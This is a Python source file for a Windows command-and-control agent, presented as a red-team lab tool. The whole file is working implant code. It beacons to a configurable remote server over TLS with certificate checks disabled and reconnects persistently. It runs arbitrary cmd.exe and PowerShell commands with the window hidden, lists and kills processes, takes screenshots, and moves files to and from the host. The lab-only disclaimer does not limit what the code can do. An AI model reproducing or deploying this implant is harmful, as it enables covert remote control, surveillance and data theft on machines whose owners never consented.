#!/usr/bin/env python3
"""
c2_agent.py — Advanced Windows lab agent
Strictly for authorized internal Red Team lab testing only.
"""

from __future__ import annotations

import argparse
import base64
import json
import logging
import os
import platform
import socket
import ssl
import struct
import subprocess
import sys
import time
import uuid
from pathlib import Path
from typing import Optional

try:
    import win32api
    import win32con
    CREATE_NO_WINDOW = 0x08000000
except ImportError:
    CREATE_NO_WINDOW = 0

CONFIG_PATH = Path(os.environ.get("C2_CONFIG", "config.json"))

def resolve_config_path(explicit: Optional[str] = None) -> Path:
    """Locate config.json: explicit path, next to executable (frozen or script), then CWD."""
    if explicit and explicit != "config.json":
        p = Path(explicit)
        if p.is_file():
            return p
    # PyInstaller frozen: sys.executable is the .exe
    candidates = []
    if getattr(sys, "frozen", False):
        exe_dir = Path(sys.executable).resolve().parent
        candidates.append(exe_dir / "config.json")
        # also check bundled data dir
        meipass = getattr(sys, "_MEIPASS", None)
        if meipass:
            candidates.append(Path(meipass) / "config.json")
    else:
        script_dir = Path(__file__).resolve().parent
        candidates.append(script_dir / "config.json")
    candidates.append(Path.cwd() / "config.json")
    candidates.append(Path("config.json"))
    for c in candidates:
        if c.is_file():
            return c
    # fallback to first candidate so load_config can use defaults
    return candidates[0] if candidates else Path("config.json")

def load_config(path: Path) -> dict:
    defaults = {
        "host": "127.0.0.1",
        "port": 4443,
        "secret": "lab-secret-change-me-immediately",
        "tls": {"enabled": True, "verify_agent": False, "cert_file": None},
        "timeouts": {"command_seconds": 120, "heartbeat_seconds": 30, "auth_seconds": 15},
        "features": {"file_transfer": True, "screenshot": True, "persist": False, "agent_local_log": False},
        "reconnect": {"initial_delay": 2, "max_delay": 60, "multiplier": 1.8},
        "chunk_size": 65536,
    }
    cfg = json.loads(json.dumps(defaults))
    if path.is_file():
        try:
            with open(path, "r", encoding="utf-8") as f:
                user = json.load(f)
            for k, v in user.items():
                if isinstance(v, dict) and isinstance(cfg.get(k), dict):
                    cfg[k].update(v)
                else:
                    cfg[k] = v
        except Exception:
            pass
    return cfg

HEADER_LEN = 4
MAX_FRAME = 32 * 1024 * 1024

def send_frame(sock: socket.socket, obj: dict) -> None:
    body = json.dumps(obj, ensure_ascii=False, separators=(",", ":")).encode("utf-8")
    if len(body) > MAX_FRAME:
        raise ValueError("frame too large")
    sock.sendall(struct.pack(">I", len(body)) + body)

def recv_exact(sock: socket.socket, n: int) -> bytes:
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("closed")
        buf += chunk
    return buf

def recv_frame(sock: socket.socket) -> dict:
    header = recv_exact(sock, HEADER_LEN)
    length = struct.unpack(">I", header)[0]
    if length > MAX_FRAME:
        raise ValueError("too large")
    body = recv_exact(sock, length)
    return json.loads(body.decode("utf-8"))

class Agent:
    def __init__(self, cfg: dict):
        self.cfg = cfg
        self.host = cfg["host"]
        self.port = int(cfg["port"])
        self.secret = cfg["secret"]
        self.tls = cfg.get("tls", {})
        self.features = cfg.get("features", {})
        self.reconnect = cfg.get("reconnect", {})
        self.chunk_size = int(cfg.get("chunk_size", 65536))
        self.agent_id = uuid.uuid4().hex[:8]
        self.hostname = platform.node()
        self.running = True
        self.sock: Optional[socket.socket] = None
        if self.features.get("agent_local_log"):
            logging.basicConfig(filename="agent.log", level=logging.INFO, format="%(asctime)s %(message)s")
        else:
            logging.basicConfig(level=logging.WARNING)
        self.log = logging.getLogger("agent")

    def connect(self) -> socket.socket:
        raw = socket.create_connection((self.host, self.port), timeout=10)
        if self.tls.get("enabled", True):
            ctx = ssl.create_default_context()
            if not self.tls.get("verify_agent", False):
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                print("[!] TLS verify disabled (lab config)")
            sock = ctx.wrap_socket(raw, server_hostname=self.host)
        else:
            sock = raw
        return sock

    def run(self):
        delay = self.reconnect.get("initial_delay", 2)
        max_delay = self.reconnect.get("max_delay", 60)
        mult = self.reconnect.get("multiplier", 1.8)
        while self.running:
            try:
                self.sock = self.connect()
                self._auth()
                delay = self.reconnect.get("initial_delay", 2)
                self._loop()
            except Exception as e:
                self.log.warning(f"connection lost: {e}")
                try:
                    if self.sock:
                        self.sock.close()
                except Exception:
                    pass
                time.sleep(delay)
                delay = min(delay * mult, max_delay)

    def _auth(self):
        send_frame(self.sock, {
            "type": "auth",
            "token": self.secret,
            "agent_id": self.agent_id,
            "hostname": self.hostname,
            "os": platform.platform(),
        })
        resp = recv_frame(self.sock)
        if resp.get("type") != "auth_ok":
            raise RuntimeError(f"auth failed: {resp}")
        self.agent_id = resp.get("agent_id", self.agent_id)
        print(f"[+] authenticated as {self.agent_id}")

    def _loop(self):
        while self.running:
            frame = recv_frame(self.sock)
            ftype = frame.get("type")
            if ftype == "ping":
                send_frame(self.sock, {"type": "pong"})
            elif ftype == "exec":
                self._handle_exec(frame)
            elif ftype == "upload":
                self._handle_upload(frame)
            elif ftype == "download":
                self._handle_download(frame)
            else:
                send_frame(self.sock, {"type": "error", "message": f"unknown {ftype}"})

    def _handle_exec(self, frame: dict):
        mode = frame.get("mode", "cmd")
        cmd = frame.get("cmd", "")
        timeout = frame.get("timeout", 120)
        try:
            if mode == "sysinfo":
                out = self._sysinfo()
                code = 0
            elif mode == "pslist":
                out = self._pslist()
                code = 0
            elif mode == "kill":
                out, code = self._kill(cmd)
            elif mode == "screenshot":
                out, code, extra = self._screenshot()
                if extra:
                    send_frame(self.sock, {"type": "result", "cmd": "screenshot", "exit_code": code, "output": out, **extra})
                    return
            elif mode == "cmd":
                out, code = self._run(["cmd.exe", "/c", cmd], timeout)
            elif mode == "ps":
                out, code = self._run(["powershell.exe", "-NoProfile", "-NonInteractive", "-Command", cmd], timeout)
            else:
                out, code = f"unknown mode {mode}", 1
            send_frame(self.sock, {"type": "result", "cmd": f"{mode} {cmd}", "exit_code": code, "output": out, "size": len(out)})
        except Exception as e:
            send_frame(self.sock, {"type": "result", "cmd": f"{mode} {cmd}", "exit_code": 1, "output": str(e)})

    def _run(self, argv: list, timeout: int) -> tuple[str, int]:
        try:
            p = subprocess.run(
                argv,
                capture_output=True,
                text=True,
                timeout=timeout,
                creationflags=CREATE_NO_WINDOW,
                encoding="utf-8",
                errors="replace",
            )
            return (p.stdout or "") + (p.stderr or ""), p.returncode
        except subprocess.TimeoutExpired:
            return "timeout", 124
        except Exception as e:
            return str(e), 1

    def _sysinfo(self) -> str:
        import socket as s
        ips = []
        try:
            hostname = s.gethostname()
            ips = s.gethostbyname_ex(hostname)[2]
        except Exception:
            pass
        return json.dumps({
            "hostname": platform.node(),
            "user": os.environ.get("USERNAME", ""),
            "os": platform.platform(),
            "arch": platform.machine(),
            "ips": ips,
            "uptime_s": int(time.time() - os.path.getctime("C:\\Windows\\System32\\kernel32.dll") if os.path.exists("C:\\Windows\\System32\\kernel32.dll") else 0),
        }, indent=2)

    def _pslist(self) -> str:
        out, _ = self._run(["tasklist", "/fo", "csv"], 30)
        return out

    def _kill(self, pid_str: str) -> tuple[str, int]:
        try:
            pid = int(pid_str.strip())
            out, code = self._run(["taskkill", "/F", "/PID", str(pid)], 15)
            return out, code
        except Exception as e:
            return str(e), 1

    def _screenshot(self) -> tuple[str, int, dict]:
        if not self.features.get("screenshot", True):
            return "screenshot disabled", 1, {}
        try:
            from PIL import ImageGrab
            img = ImageGrab.grab()
            buf = Path("temp_shot.png")
            img.save(buf, "PNG")
            data = buf.read_bytes()
            buf.unlink(missing_ok=True)
            return "screenshot ok", 0, {"file_b64": base64.b64encode(data).decode(), "filename": "screenshot.png"}
        except Exception as e:
            return f"screenshot failed: {e}", 1, {}

    def _handle_upload(self, frame: dict):
        if not self.features.get("file_transfer", True):
            send_frame(self.sock, {"type": "error", "message": "file_transfer disabled"})
            return
        remote = frame.get("filename", "upload.bin")
        chunk = base64.b64decode(frame.get("chunk_b64", ""))
        mode = "ab" if frame.get("seq", 0) > 0 else "wb"
        with open(remote, mode) as f:
            f.write(chunk)
        if frame.get("done"):
            send_frame(self.sock, {"type": "result", "cmd": f"upload {remote}", "exit_code": 0, "output": "upload complete"})

    def _handle_download(self, frame: dict):
        if not self.features.get("file_transfer", True):
            send_frame(self.sock, {"type": "error", "message": "file_transfer disabled"})
            return
        path = frame.get("path", "")
        p = Path(path)
        if not p.is_file():
            send_frame(self.sock, {"type": "result", "cmd": f"download {path}", "exit_code": 1, "output": "not found"})
            return
        data = p.read_bytes()
        if len(data) > 8 * 1024 * 1024:
            send_frame(self.sock, {"type": "result", "cmd": f"download {path}", "exit_code": 1, "output": "file too large for single frame"})
            return
        send_frame(self.sock, {
            "type": "result",
            "cmd": f"download {path}",
            "exit_code": 0,
            "output": f"downloaded {len(data)} bytes",
            "file_b64": base64.b64encode(data).decode(),
            "filename": p.name,
        })

def main():
    ap = argparse.ArgumentParser(description="Authorized lab C2 agent. Loads config.json automatically when no args given.")
    ap.add_argument("--host", help="Override host from config")
    ap.add_argument("--port", type=int, help="Override port from config")
    ap.add_argument("--token", help="Override secret/token from config")
    ap.add_argument("--config", help="Explicit path to config.json")
    args = ap.parse_args()

    # Prefer EXE-adjacent or CWD config when no explicit --config
    cfg_path = resolve_config_path(args.config)
    cfg = load_config(cfg_path)

    if args.host:
        cfg["host"] = args.host
    if args.port:
        cfg["port"] = args.port
    if args.token:
        cfg["secret"] = args.token

    # Ensure required keys present
    if "host" not in cfg or "port" not in cfg or "secret" not in cfg:
        print("config missing required keys (host/port/secret)", file=sys.stderr)
        sys.exit(1)

    print(f"[+] using config: {cfg_path} (host={cfg['host']}:{cfg['port']})")
    agent = Agent(cfg)
    try:
        agent.run()
    except KeyboardInterrupt:
        agent.running = False

if __name__ == "__main__":
    main()
